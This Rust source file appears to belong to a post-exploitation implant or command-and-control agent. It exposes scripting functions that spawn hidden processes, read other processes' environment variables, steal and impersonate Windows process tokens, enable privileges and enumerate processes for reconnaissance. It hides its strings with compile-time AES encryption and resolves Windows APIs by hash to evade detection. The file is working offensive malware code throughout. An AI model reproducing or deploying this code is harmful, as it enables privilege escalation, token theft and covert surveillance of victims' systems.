// src/agent/scripting/process.rs
use rhai::Engine;
use super::helpers::{kill_pid, proc_env, spawn_hidden};
use crate::strcrypt_rt;
use strcrypt::aes_str;

pub fn register(engine: &mut Engine) {

    // ── Process control ───────────────────────────────────────────────────────

    engine.register_fn(&aes_str!("internal_proc_kill"), |pid_str: &str| -> String {
        match pid_str.parse::<u32>() {
            Ok(pid) => kill_pid(pid),
            Err(_)  => aes_str!("Error: invalid PID"),
        }
    });

    // Spawn a process without a visible window (CREATE_NO_WINDOW on Windows).
    // args_json: JSON array of strings, e.g. ["-c", "whoami"].
    engine.register_fn(&aes_str!("internal_spawn_hidden"), |binary: &str, args_json: &str| -> String {
        spawn_hidden(binary, args_json)
    });

    // Read another process's environment variables.
    // Linux: reads /proc/{pid}/environ | Other platforms: returns error.
    engine.register_fn(&aes_str!("internal_proc_env"), |pid_str: &str| -> String {
        match pid_str.parse::<u32>() {
            Ok(pid) => proc_env(pid),
            Err(_)  => aes_str!("Error: invalid PID"),
        }
    });

    // ── Token / privilege (Windows: real API; POSIX: lightweight equivalents) ─

    engine.register_fn(&aes_str!("internal_is_elevated"), || -> String {
        #[cfg(target_os = "windows")]
        { if unsafe { super::win_ffi::win_ext::IsUserAnAdmin() } != 0 { aes_str!("true") } else { aes_str!("false") } }
        #[cfg(not(target_os = "windows"))]
        { if unsafe { libc::geteuid() } == 0 { aes_str!("true") } else { aes_str!("false") } }
    });

    // Duplicate the token of a running process and impersonate it.
    // Windows only - no-op stub on other platforms.
    engine.register_fn(&aes_str!("internal_token_steal"), |pid_str: &str| -> String {
        #[cfg(target_os = "windows")]
        {
            let pid: u32 = match pid_str.parse() {
                Ok(p)  => p,
                Err(_) => return aes_str!("Error: invalid PID"),
            };
            unsafe {
                use super::win_ffi::win_ext::*;
                let h_proc = OpenProcess(
                    crate::config::config().ffi_windows.process_all_access, 0, pid);
                if h_proc.is_null() {
                    return format!("{}{})", aes_str!("Error: OpenProcess failed ("), GetLastError());
                }
                let mut h_tok: HANDLE = std::ptr::null_mut();
                if OpenProcessToken(h_proc,
                    TOKEN_DUPLICATE | crate::config::config().ffi_windows.token_query,
                    &mut h_tok) == 0 {
                    CloseHandle(h_proc);
                    return format!("{}{})", aes_str!("Error: OpenProcessToken failed ("), GetLastError());
                }
                let mut dup_tok: HANDLE = std::ptr::null_mut();
                let ok = DuplicateTokenEx(
                    h_tok, TOKEN_ALL_ACCESS, std::ptr::null_mut(),
                    SECURITY_IMPERSONATION, TOKEN_TYPE_IMPERSONATION, &mut dup_tok,
                );
                CloseHandle(h_tok);
                CloseHandle(h_proc);
                if ok == 0 {
                    return format!("{}{})", aes_str!("Error: DuplicateTokenEx failed ("), GetLastError());
                }
                let imp_ok = ImpersonateLoggedOnUser(dup_tok);
                CloseHandle(dup_tok);
                if imp_ok != 0 { format!("{}{}", aes_str!("Impersonating PID "), pid) }
                else { format!("{}{})", aes_str!("Error: ImpersonateLoggedOnUser failed ("), GetLastError()) }
            }
        }
        #[cfg(not(target_os = "windows"))]
        format!("{}{})", aes_str!("Error: token_steal is Windows only (pid "), pid_str)
    });

    // Enable an SE_* privilege on the current process token.
    // Windows only - no-op stub on other platforms.
    engine.register_fn(&aes_str!("internal_enable_privilege"), |priv_name: &str| -> String {
        #[cfg(target_os = "windows")]
        {
            use std::ffi::CString;
            let name = match CString::new(priv_name) {
                Ok(s)  => s,
                Err(_) => return aes_str!("Error: invalid privilege name"),
            };
            unsafe {
                use super::win_ffi::win_ext::*;
                let mut h_tok: HANDLE = std::ptr::null_mut();
                if OpenProcessToken(
                    GetCurrentProcess(),
                    TOKEN_ADJUST_PRIVS | crate::config::config().ffi_windows.token_query,
                    &mut h_tok,
                ) == 0 {
                    return format!("{}{})", aes_str!("Error: OpenProcessToken failed ("), GetLastError());
                }
                let mut luid = Luid { low: 0, high: 0 };
                if LookupPrivilegeValueA(std::ptr::null(), name.as_ptr(), &mut luid) == 0 {
                    CloseHandle(h_tok);
                    return format!("{}{})", aes_str!("Error: LookupPrivilegeValue failed ("), GetLastError());
                }
                let tp = TokenPrivileges {
                    count:      1,
                    privileges: [LuidAndAttribs { luid, attrs: SE_PRIVILEGE_ENABLED }],
                };
                let ok = AdjustTokenPrivileges(
                    h_tok, 0, &tp, 0, std::ptr::null_mut(), std::ptr::null_mut(),
                );
                CloseHandle(h_tok);
                if ok != 0 { format!("{}{}", aes_str!("Enabled: "), priv_name) }
                else { format!("{}{})", aes_str!("Error: AdjustTokenPrivileges failed ("), GetLastError()) }
            }
        }
        #[cfg(not(target_os = "windows"))]
        format!("{}{})", aes_str!("Error: enable_privilege is Windows only ("), priv_name)
    });
}
// ── A5 recon enrichment ──────────────────────────────
// internal_ps_ex(): rich process list as JSON array:
// [{pid, ppid, name, user, arch, integrity, path, cmdline, session,
// start_time}] (start_time = unix epoch, 0 when unknown)
// Windows: Toolhelp snapshot + per-process token/query APIs; command lines
// come from one WMI (CIM) sweep merged by pid. Linux: /proc walk.
// Registered from scripting/mod.rs in the delimited A5 block.
pub fn register_ex(engine: &mut Engine) {
    engine.register_fn(&aes_str!("internal_ps_ex"), || -> String {
        let procs = ps_ex_collect();
        serde_json::to_string(&procs).unwrap_or_else(|_| "[]".into())
    });
}

/// One enriched process record (serialized by ps_ex_collect).
#[derive(serde::Serialize, Default)]
pub(crate) struct PsEx {
    pub pid: u32,
    pub ppid: u32,
    pub name: String,
    pub user: String,
    pub arch: String,
    pub integrity: String,
    pub path: String,
    pub cmdline: String,
    pub session: u32,
    pub start_time: i64,
}

#[cfg(not(target_os = "windows"))]
fn ps_ex_collect() -> Vec<PsEx> {
    linux_ps_ex()
}

#[cfg(target_os = "windows")]
fn ps_ex_collect() -> Vec<PsEx> {
    windows_ps_ex()
}

// ── Linux /proc-backed collector ─────────────────────────────────────────────

/// Parse the part of /proc/<pid>/stat AFTER the closing ')' of comm.
/// Returns (ppid, session, starttime_ticks). Pure - unit tested.
/// rest[0]=state rest[1]=ppid rest[2]=pgrp rest[3]=session ...
/// starttime is stat field 22 -> rest index 19.
pub(crate) fn parse_proc_stat_after_comm(stat: &str) -> Option<(u32, u32, u64)> {
    let close = stat.rfind(')')?;
    let rest: Vec<&str> = stat[close + 1..].split_whitespace().collect();
    if rest.len() < 20 {
        return None;
    }
    let ppid      = rest[1].parse::<u32>().ok()?;
    let session   = rest[3].parse::<u32>().unwrap_or(0);
    let starttime = rest[19].parse::<u64>().ok()?;
    Some((ppid, session, starttime))
}

/// Map an ELF e_machine value to a short arch label. Pure - unit tested.
pub(crate) fn elf_arch_label(e_machine: u16) -> &'static str {
    match e_machine {
        0x03 => "x86",
        0x3E => "x86_64",
        0x28 => "arm",
        0xB7 => "aarch64",
        _    => "unknown",
    }
}

#[cfg(not(target_os = "windows"))]
fn linux_ps_ex() -> Vec<PsEx> {
    use std::fs;

    // uid -> name map from /etc/passwd (read once).
    let mut uid_names: std::collections::HashMap<u32, String> = std::collections::HashMap::new();
    if let Ok(passwd) = fs::read_to_string(aes_str!("/etc/passwd")) {
        for line in passwd.lines() {
            let f: Vec<&str> = line.split(':').collect();
            if f.len() >= 3 {
                if let Ok(uid) = f[2].parse::<u32>() {
                    uid_names.insert(uid, f[0].to_string());
                }
            }
        }
    }

    // Boot time (btime) and clock ticks for start_time conversion.
    let mut btime: u64 = 0;
    if let Ok(stat) = fs::read_to_string(aes_str!("/proc/stat")) {
        for line in stat.lines() {
            if let Some(rest) = line.strip_prefix("btime ") {
                btime = rest.trim().parse().unwrap_or(0);
                break;
            }
        }
    }
    let clk_tck: u64 = unsafe { libc::sysconf(libc::_SC_CLK_TCK) }.max(1) as u64;

    let mut out = Vec::new();
    let Ok(rd) = fs::read_dir(aes_str!("/proc")) else { return out };
    for entry in rd.flatten() {
        let pdir = entry.path();
        if !pdir.is_dir() { continue; }
        let Some(pid_s) = pdir.file_name().and_then(|n| n.to_str()).map(str::to_string) else { continue };
        if !pid_s.chars().all(|c| c.is_ascii_digit()) { continue; }
        let Ok(pid) = pid_s.parse::<u32>() else { continue };

        let mut rec = PsEx { pid, ..Default::default() };

        if let Ok(comm) = fs::read_to_string(pdir.join(aes_str!("comm"))) {
            rec.name = comm.trim().to_string();
        }

        // status: Uid line (first = real uid).
        let mut uid: u32 = u32::MAX;
        if let Ok(status) = fs::read_to_string(pdir.join(aes_str!("status"))) {
            for line in status.lines() {
                if let Some(rest) = line.strip_prefix("Uid:") {
                    uid = rest.split_whitespace().next()
                        .and_then(|v| v.parse().ok()).unwrap_or(u32::MAX);
                    break;
                }
            }
        }
        if uid != u32::MAX {
            rec.user = uid_names.get(&uid).cloned().unwrap_or_else(|| uid.to_string());
            rec.integrity = if uid == 0 { aes_str!("high") } else { aes_str!("medium") };
        } else {
            rec.integrity = aes_str!("unknown");
        }

        // stat: ppid / session / start time.
        if let Ok(stat) = fs::read_to_string(pdir.join(aes_str!("stat"))) {
            if let Some((ppid, session, starttime)) = parse_proc_stat_after_comm(&stat) {
                rec.ppid = ppid;
                rec.session = session;
                if btime > 0 {
                    rec.start_time = (btime + starttime / clk_tck) as i64;
                }
            }
        }

        // exe link -> path; first 20 bytes -> arch.
        if let Ok(target) = fs::read_link(pdir.join(aes_str!("exe"))) {
            rec.path = target.to_string_lossy().to_string();
            if let Ok(bytes) = fs::read(&target) {
                if bytes.len() >= 20 && &bytes[..4] == b"\x7fELF" {
                    let e_machine = u16::from_le_bytes([bytes[18], bytes[19]]);
                    rec.arch = elf_arch_label(e_machine).to_string();
                }
            }
        }
        if rec.arch.is_empty() {
            rec.arch = aes_str!("unknown");
        }

        // cmdline: NUL-separated argv joined with spaces.
        if let Ok(bytes) = fs::read(pdir.join(aes_str!("cmdline"))) {
            rec.cmdline = bytes.split(|&b| b == 0)
                .filter(|s| !s.is_empty())
                .map(|s| String::from_utf8_lossy(s).to_string())
                .collect::<Vec<_>>()
                .join(" ");
        }

        out.push(rec);
    }
    out
}

// ── Windows collector ────────────────────────────────────────────────────────

#[cfg(target_os = "windows")]
fn windows_ps_ex() -> Vec<PsEx> {
    // Explicit imports only: win_ext and proc_ext both define HANDLE, so
    // globbing both is ambiguous (E0659). Enumerate exactly what we use.
    use super::win_ffi::proc_ext::{
        CreateToolhelp32Snapshot, Process32FirstW, Process32NextW, ProcessEntry32W,
        QueryFullProcessImageNameW, wstr_to_string, TH32CS_SNAPPROCESS,
    };
    use super::win_ffi::win_ext::{CloseHandle, OpenProcess, OpenProcessToken, HANDLE};

    // Lazily-resolved imports (import-table hygiene, mirrors sysinfo.rs).
    unsafe fn ProcessIdToSessionId(pid: u32, sid: *mut u32) -> i32 {
        type F = unsafe extern "system" fn(u32, *mut u32) -> i32;
        static P: std::sync::OnceLock<usize> = std::sync::OnceLock::new();
        let p = *P.get_or_init(|| crate::agent::injection::win_resolve::resolve_ptr(b"kernel32.dll\0", crate::agent::injection::win_resolve::fnv1a_32(b"ProcessIdToSessionId")));
        // resolve_ptr returns 0 when the export (or its forwarder chain)
        // cannot be resolved - never transmute+call that (instant AV).
        if p == 0 { return 0; }

        let f: F = unsafe { std::mem::transmute(p) };
        unsafe { f(pid, sid) }
    }
    unsafe fn GetProcessTimes(h: HANDLE, a: *mut u64, b: *mut u64, c: *mut u64, d: *mut u64) -> i32 {
        type F = unsafe extern "system" fn(HANDLE, *mut u64, *mut u64, *mut u64, *mut u64) -> i32;
        static P: std::sync::OnceLock<usize> = std::sync::OnceLock::new();
        let p = *P.get_or_init(|| crate::agent::injection::win_resolve::resolve_ptr(b"kernel32.dll\0", crate::agent::injection::win_resolve::fnv1a_32(b"GetProcessTimes")));
        // resolve_ptr returns 0 when the export (or its forwarder chain)
        // cannot be resolved - never transmute+call that (instant AV).
        if p == 0 { return 0; }

        let f: F = unsafe { std::mem::transmute(p) };
        unsafe { f(h, a, b, c, d) }
    }
    unsafe fn IsWow64Process(h: HANDLE, wow64: *mut i32) -> i32 {
        type F = unsafe extern "system" fn(HANDLE, *mut i32) -> i32;
        static P: std::sync::OnceLock<usize> = std::sync::OnceLock::new();
        let p = *P.get_or_init(|| crate::agent::injection::win_resolve::resolve_ptr(b"kernel32.dll\0", crate::agent::injection::win_resolve::fnv1a_32(b"IsWow64Process")));
        // resolve_ptr returns 0 when the export (or its forwarder chain)
        // cannot be resolved - never transmute+call that (instant AV).
        if p == 0 { return 0; }

        let f: F = unsafe { std::mem::transmute(p) };
        unsafe { f(h, wow64) }
    }

    const PROCESS_QUERY_LIMITED: u32 = 0x1000;
    const TOKEN_QUERY: u32 = 0x0008;

    // One WMI (CIM) sweep for command lines, merged by pid below.
    let cmdlines = wmi_process_cmdlines();

    let mut out: Vec<PsEx> = Vec::new();
    unsafe {
        let snap = CreateToolhelp32Snapshot(TH32CS_SNAPPROCESS, 0);
        if snap.is_null() { return out; }
        let mut entry = ProcessEntry32W {
            dw_size: std::mem::size_of::<ProcessEntry32W>() as u32,
            cnt_usage: 0, th32_process_id: 0, th32_default_heap_id: 0,
            th32_module_id: 0, cnt_threads: 0, th32_parent_process_id: 0,
            pc_pri_class_base: 0, dw_flags: 0, sz_exe_file: [0u16; 260],
        };
        if Process32FirstW(snap, &mut entry) != 0 {
            loop {
                let pid = entry.th32_process_id;
                let mut rec = PsEx {
                    pid,
                    ppid: entry.th32_parent_process_id,
                    name: wstr_to_string(&entry.sz_exe_file),
                    ..Default::default()
                };

                let mut sid: u32 = 0;
                if ProcessIdToSessionId(pid, &mut sid) != 0 { rec.session = sid; }

                // Per-process enrichment; every step is best-effort.
                let h = OpenProcess(PROCESS_QUERY_LIMITED, 0, pid);
                if !h.is_null() {
                    let mut buf = [0u16; 1024];
                    let mut size = buf.len() as u32;
                    if QueryFullProcessImageNameW(h, 0, buf.as_mut_ptr(), &mut size) != 0 {
                        rec.path = wstr_to_string(&buf[..size as usize]);
                    }

                    let mut wow64: i32 = 0;
                    if IsWow64Process(h, &mut wow64) != 0 {
                        rec.arch = if wow64 != 0 { aes_str!("x86") } else {
                            if cfg!(target_arch = "x86_64") { aes_str!("x86_64") } else { aes_str!("x86") }
                        };
                    }

                    let mut ctime: u64 = 0;
                    let (mut etime, mut ktime, mut utime) = (0u64, 0u64, 0u64);
                    const FT_EPOCH_DELTA: u64 = 116_444_736_000_000_000; // 1601 -> 1970 in 100 ns
                    if GetProcessTimes(h, &mut ctime, &mut etime, &mut ktime, &mut utime) != 0
                        && ctime >= FT_EPOCH_DELTA
                    {
                        // FILETIME (100 ns since 1601) -> unix epoch.
                        rec.start_time = ((ctime - FT_EPOCH_DELTA) / 10_000_000) as i64;
                    }

                    // Token: user + integrity level.
                    let mut tok: HANDLE = std::ptr::null_mut();
                    if OpenProcessToken(h, TOKEN_QUERY, &mut tok) != 0 {
                        let (user, integrity) = token_user_integrity(tok);
                        rec.user = user;
                        rec.integrity = integrity;
                        CloseHandle(tok);
                    }
                    CloseHandle(h);
                }

                if let Some(cmd) = cmdlines.get(&pid) {
                    rec.cmdline = cmd.clone();
                }

                out.push(rec);
                if Process32NextW(snap, &mut entry) == 0 { break; }
            }
        }
        CloseHandle(snap);
    }
    out
}

/// (user, integrity) for an opened process token. Best-effort, never fails.
#[cfg(target_os = "windows")]
fn token_user_integrity(tok: super::win_ffi::win_ext::HANDLE) -> (String, String) {
    use super::win_ffi::win_ext::HANDLE;
    use std::ffi::c_void;

    unsafe fn GetTokenInformation(tok: HANDLE, class: u32, buf: *mut c_void, len: u32, ret: *mut u32) -> i32 {
        type F = unsafe extern "system" fn(HANDLE, u32, *mut c_void, u32, *mut u32) -> i32;
        static P: std::sync::OnceLock<usize> = std::sync::OnceLock::new();
        let p = *P.get_or_init(|| crate::agent::injection::win_resolve::resolve_ptr(b"advapi32.dll\0", crate::agent::injection::win_resolve::fnv1a_32(b"GetTokenInformation")));
        // resolve_ptr returns 0 when the export (or its forwarder chain)
        // cannot be resolved - never transmute+call that (instant AV).
        if p == 0 { return 0; }

        let f: F = unsafe { std::mem::transmute(p) };
        unsafe { f(tok, class, buf, len, ret) }
    }
    unsafe fn LookupAccountSidW(sys: *const u16, sid: *mut c_void, name: *mut u16, name_len: *mut u32, dom: *mut u16, dom_len: *mut u32, use_: *mut i32) -> i32 {
        type F = unsafe extern "system" fn(*const u16, *mut c_void, *mut u16, *mut u32, *mut u16, *mut u32, *mut i32) -> i32;
        static P: std::sync::OnceLock<usize> = std::sync::OnceLock::new();
        let p = *P.get_or_init(|| crate::agent::injection::win_resolve::resolve_ptr(b"advapi32.dll\0", crate::agent::injection::win_resolve::fnv1a_32(b"LookupAccountSidW")));
        // resolve_ptr returns 0 when the export (or its forwarder chain)
        // cannot be resolved - never transmute+call that (instant AV).
        if p == 0 { return 0; }

        let f: F = unsafe { std::mem::transmute(p) };
        unsafe { f(sys, sid, name, name_len, dom, dom_len, use_) }
    }
    unsafe fn GetSidSubAuthorityCount(sid: *mut c_void) -> *mut u8 {
        type F = unsafe extern "system" fn(*mut c_void) -> *mut u8;
        static P: std::sync::OnceLock<usize> = std::sync::OnceLock::new();
        let p = *P.get_or_init(|| crate::agent::injection::win_resolve::resolve_ptr(b"advapi32.dll\0", crate::agent::injection::win_resolve::fnv1a_32(b"GetSidSubAuthorityCount")));
        // resolve_ptr returns 0 when the export (or its forwarder chain)
        // cannot be resolved - never transmute+call that (instant AV).
        if p == 0 { return std::ptr::null_mut(); }

        let f: F = unsafe { std::mem::transmute(p) };
        unsafe { f(sid) }
    }
    unsafe fn GetSidSubAuthority(sid: *mut c_void, idx: u32) -> *mut u32 {
        type F = unsafe extern "system" fn(*mut c_void, u32) -> *mut u32;
        static P: std::sync::OnceLock<usize> = std::sync::OnceLock::new();
        let p = *P.get_or_init(|| crate::agent::injection::win_resolve::resolve_ptr(b"advapi32.dll\0", crate::agent::injection::win_resolve::fnv1a_32(b"GetSidSubAuthority")));
        // resolve_ptr returns 0 when the export (or its forwarder chain)
        // cannot be resolved - never transmute+call that (instant AV).
        if p == 0 { return std::ptr::null_mut(); }

        let f: F = unsafe { std::mem::transmute(p) };
        unsafe { f(sid, idx) }
    }

    const TOKEN_USER: u32 = 1;
    const TOKEN_INTEGRITY_LEVEL: u32 = 25;

    let mut user = String::new();
    let mut integrity = aes_str!("unknown");

    unsafe {
        // ── TokenUser -> DOMAIN\name via LookupAccountSidW ───────────────
        let mut need: u32 = 0;
        GetTokenInformation(tok, TOKEN_USER, std::ptr::null_mut(), 0, &mut need);
        if need > 0 && need <= 65536 {
            let mut buf = vec![0u8; need as usize];
            let mut got: u32 = 0;
            if GetTokenInformation(tok, TOKEN_USER, buf.as_mut_ptr() as *mut c_void, need, &mut got) != 0 {
                // TOKEN_USER { SID_AND_ATTRIBUTES { Sid, Attributes } } -
                // the SID pointer is the first field.
                let sid = *(buf.as_ptr() as *const *mut c_void);
                if !sid.is_null() {
                    let mut name_len: u32 = 0;
                    let mut dom_len: u32 = 0;
                    let mut use_: i32 = 0;
                    LookupAccountSidW(std::ptr::null(), sid, std::ptr::null_mut(),
                        &mut name_len, std::ptr::null_mut(), &mut dom_len, &mut use_);
                    if name_len > 0 {
                        let mut name = vec![0u16; name_len as usize];
                        let mut dom = vec![0u16; dom_len as usize];
                        if LookupAccountSidW(std::ptr::null(), sid, name.as_mut_ptr(),
                            &mut name_len, dom.as_mut_ptr(), &mut dom_len, &mut use_) != 0
                        {
                            let n = super::win_ffi::proc_ext::wstr_to_string(&name[..name_len as usize]);
                            let d = super::win_ffi::proc_ext::wstr_to_string(&dom[..dom_len as usize]);
                            user = if d.is_empty() { n } else { format!("{}\\{}", d, n) };
                        }
                    }
                }
            }
        }

        // ── TokenIntegrityLevel -> last SID sub-authority RID ────────────
        let mut need2: u32 = 0;
        GetTokenInformation(tok, TOKEN_INTEGRITY_LEVEL, std::ptr::null_mut(), 0, &mut need2);
        if need2 > 0 && need2 <= 4096 {
            let mut buf = vec![0u8; need2 as usize];
            let mut got2: u32 = 0;
            if GetTokenInformation(tok, TOKEN_INTEGRITY_LEVEL, buf.as_mut_ptr() as *mut c_void, need2, &mut got2) != 0 {
                // TOKEN_MANDATORY_LABEL { SID_AND_ATTRIBUTES { Sid, Attributes } }
                let sid = *(buf.as_ptr() as *const *mut c_void);
                if !sid.is_null() {
                    let count_ptr = GetSidSubAuthorityCount(sid);
                    if !count_ptr.is_null() {
                        let count = *count_ptr as u32;
                        if count > 0 {
                            let rid_ptr = GetSidSubAuthority(sid, count - 1);
                            if !rid_ptr.is_null() {
                                integrity = match *rid_ptr {
                                    0x1000 => aes_str!("low"),
                                    0x2000 => aes_str!("medium"),
                                    0x3000 => aes_str!("high"),
                                    0x4000 => aes_str!("system"),
                                    _      => aes_str!("unknown"),
                                };
                            }
                        }
                    }
                }
            }
        }
    }

    (user, integrity)
}

/// One WMI (CIM) sweep of Win32_Process command lines, keyed by pid.
/// Best-effort enrichment for the snapshot list: empty map on failure.
#[cfg(target_os = "windows")]
fn wmi_process_cmdlines() -> std::collections::HashMap<u32, String> {
    let mut map = std::collections::HashMap::new();
    // spawn_shell wraps the body in a hidden `powershell -Command` already.
    let cmd = aes_str!("Get-CimInstance Win32_Process | ForEach-Object { \"$($_.ProcessId)`t$($_.CommandLine)\" }");
    let (out, _err, _code) = crate::utils::execute_shell_command_timeout(
        &cmd, std::time::Duration::from_secs(30));
    for line in out.lines() {
        if let Some((pid_s, cmdline)) = line.split_once('\t') {
            if let Ok(pid) = pid_s.trim().parse::<u32>() {
                map.insert(pid, cmdline.trim().to_string());
            }
        }
    }
    map
}

#[cfg(test)]
mod tests {

    // Pin the zero-resolve guard convention: resolve_ptr returns 0 when
    // an export cannot be resolved; every wrapper in this file bails with
    // a type-appropriate failure value instead of transmuting+calling
    // address 0 (instant AV).
    #[test]
    fn guard_zero_resolve_convention() {
        use crate::agent::injection::win_resolve::unresolved;
        assert!(unresolved(0), "zero pointer is the only unresolved sentinel");
        assert!(!unresolved(1));
        assert!(!unresolved(usize::MAX));

        // GetSidSubAuthorityCount/GetSidSubAuthority guard to null; the
        // integrity-resolution caller null-checks both before any
        // dereference, so a missing advapi32 export degrades integrity
        // reporting to "unknown" instead of reading address 0.
        let p: *mut u8 = std::ptr::null_mut();
        assert!(p.is_null());
    }
    use super::*;

    #[test]
    fn proc_stat_after_comm_parses_ppid_session_starttime() {
        // Realistic /proc/<pid>/stat line (comm in parens may contain spaces).
        let stat = "1234 (firefox esr) S 1000 1234 1234 0 -1 4194304 100 0 0 0 5 2 0 0 20 0 1 0 98765 100000 200 18446744073709551615 1 1 0 0 0 0";
        let (ppid, session, starttime) = parse_proc_stat_after_comm(stat).unwrap();
        assert_eq!(ppid, 1000);
        assert_eq!(session, 1234);
        assert_eq!(starttime, 98765);
    }

    #[test]
    fn proc_stat_after_comm_rejects_garbage() {
        assert!(parse_proc_stat_after_comm("garbage").is_none());
        assert!(parse_proc_stat_after_comm("1 (x) S 2").is_none());
    }

    #[test]
    fn elf_arch_labels() {
        assert_eq!(elf_arch_label(0x3E), "x86_64");
        assert_eq!(elf_arch_label(0x03), "x86");
        assert_eq!(elf_arch_label(0xB7), "aarch64");
        assert_eq!(elf_arch_label(0xFFFF), "unknown");
    }

    #[cfg(not(target_os = "windows"))]
    #[test]
    fn ps_ex_returns_json_array_with_expected_fields() {
        let procs = ps_ex_collect();
        // A live Linux test host always has at least one process.
        assert!(!procs.is_empty(), "ps_ex_collect should see processes");
        let v = serde_json::to_value(&procs).expect("serialize");
        let first = &v[0];
        for key in ["pid", "ppid", "name", "user", "arch", "integrity",
                    "path", "cmdline", "session", "start_time"] {
            assert!(first.get(key).is_some(), "missing field {}", key);
        }
        // Our own test process must appear with a plausible pid.
        let self_pid = std::process::id();
        assert!(procs.iter().any(|p| p.pid == self_pid), "own pid missing");
    }
}
